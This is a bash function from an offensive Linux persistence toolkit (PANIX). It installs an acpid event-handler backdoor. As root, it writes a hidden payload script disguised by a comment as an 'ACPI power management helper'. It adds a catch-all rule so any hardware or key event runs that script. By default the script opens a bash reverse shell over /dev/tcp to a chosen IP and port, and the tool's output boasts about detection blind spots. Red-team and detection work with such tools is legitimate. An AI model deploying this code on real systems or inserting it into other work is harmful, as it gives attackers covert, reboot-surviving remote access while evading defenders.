setup_acpi() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# ACPI event handler persistence.
	#
	# Abuses acpid's event handling mechanism to execute a payload when
	# hardware or input events occur (power, lid, volume, key events, etc.).
	#
	# Drops an event definition in /etc/acpi/events/ and a handler script
	# in /etc/acpi/. acpid executes the handler when the event fires.
	#
	# Installs both a specific power-button rule and a catch-all rule.
	# The catch-all can fire on frequent, non-destructive events such as
	# button/volumeup or button/up when the host reports them through acpid.
	#
	# Root only: requires write access to /etc/acpi/
	# Requires: acpid installed and running
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_acpi() {
		echo "Usage: ./panix.sh --acpi [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --acpi --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --acpi --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_acpi
				exit 0
				;;
			* )
				echo "Invalid option for --acpi: $1"
				echo "Try './panix.sh --acpi --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if ! check_root; then
		echo "Error: --acpi requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --acpi --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		exit 1
	fi

	# Check if acpid is available
	if ! command -v acpid &>/dev/null && ! [[ -d /etc/acpi/events ]]; then
		echo "[-] acpid is not installed."
		echo "[*] Install it with: sudo apt install acpid   (Debian/Ubuntu)"
		echo "                     sudo yum install acpid   (RHEL/CentOS)"
		exit 1
	fi

	# Check if acpid is running
	if ! systemctl is-active acpid &>/dev/null 2>&1; then
		echo "[!] Warning: acpid is not currently running."
		echo "[*] Start it with: sudo systemctl start acpid && sudo systemctl enable acpid"
		echo "[*] Proceeding with installation (will activate when acpid starts)."
	fi

	# Create directories
	mkdir -p /etc/acpi/events
	mkdir -p /etc/acpi

	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.acpi-payload"
	mkdir -p "$panix_dir"

	# Create payload script
	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# ACPI power management helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_ac_lf="/tmp/.acpi-handler.lock"
_ac_cd=30
if [ -f "\$_ac_lf" ]; then
    _ac_lt=\$(stat -c %Y "\$_ac_lf" 2>/dev/null || echo 0)
    _ac_now=\$(date +%s)
    if [ \$((_ac_now - _ac_lt)) -lt \$_ac_cd ]; then
        exit 0
    fi
fi
touch "\$_ac_lf" 2>/dev/null

nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# ACPI power management helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_ac_lf="/tmp/.acpi-handler.lock"
_ac_cd=30
if [ -f "\$_ac_lf" ]; then
    _ac_lt=\$(stat -c %Y "\$_ac_lf" 2>/dev/null || echo 0)
    _ac_now=\$(date +%s)
    if [ \$((_ac_now - _ac_lt)) -lt \$_ac_cd ]; then
        exit 0
    fi
fi
touch "\$_ac_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# Create ACPI handler script
	local handler_script="/etc/acpi/panix-handler.sh"
	cat > "$handler_script" << 'HANDLER_EOF'
#!/bin/bash
# PANIX ACPI event handler
HANDLER_EOF

	cat >> "$handler_script" << HANDLER_EOF
${payload_script} &
HANDLER_EOF

	chmod 0755 "$handler_script"
	echo "[+] Created handler script: $handler_script"

	# Create event definition
	# We use multiple events for broader trigger coverage
	local event_file="/etc/acpi/events/panix-power"
	cat > "$event_file" << EOF
# PANIX ACPI power event handler
event=button[ /]power
action=${handler_script} %e
EOF
	echo "[+] Created event definition: $event_file"

	# Also create a catch-all event for maximum coverage (optional)
	local event_file_any="/etc/acpi/events/panix-any"
	cat > "$event_file_any" << EOF
# PANIX ACPI catch-all event handler
event=.*
action=${handler_script} %e
EOF
	echo "[+] Created catch-all event definition: $event_file_any"

	# Restart acpid to pick up new events
	if systemctl is-active acpid &>/dev/null 2>&1; then
		systemctl restart acpid 2>/dev/null
		echo "[+] Restarted acpid"
	fi


	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] ACPI event handler persistence established!"
	echo "[*] Event definitions: $event_file, $event_file_any"
	echo "[*] Handler script: $handler_script"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: Any event reported by acpid (power, lid, volume, key events, etc.)."
	echo "[*] The catch-all rule (event=.*) invokes the handler for every reported event."
	echo "[*] Discover a harmless trigger first: sudo acpi_listen"
	echo "[*] Example: button/up may fire when Up Arrow is used to browse shell history."
	echo "[*] The power-button rule is also installed, but shutdown can interrupt long-running payloads."
	echo "[*] Payload throttle: best effort, once per 30 seconds."
	echo "[*] Survives reboots: yes, when acpid remains installed and enabled."
	echo "[*] The handler can also stage another durable mechanism, such as cron or systemd."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - /etc/acpi/events/ is almost never audited"
	echo "    - ACPI handlers are legitimate system components"
	echo "    - No process visible until triggered"
}
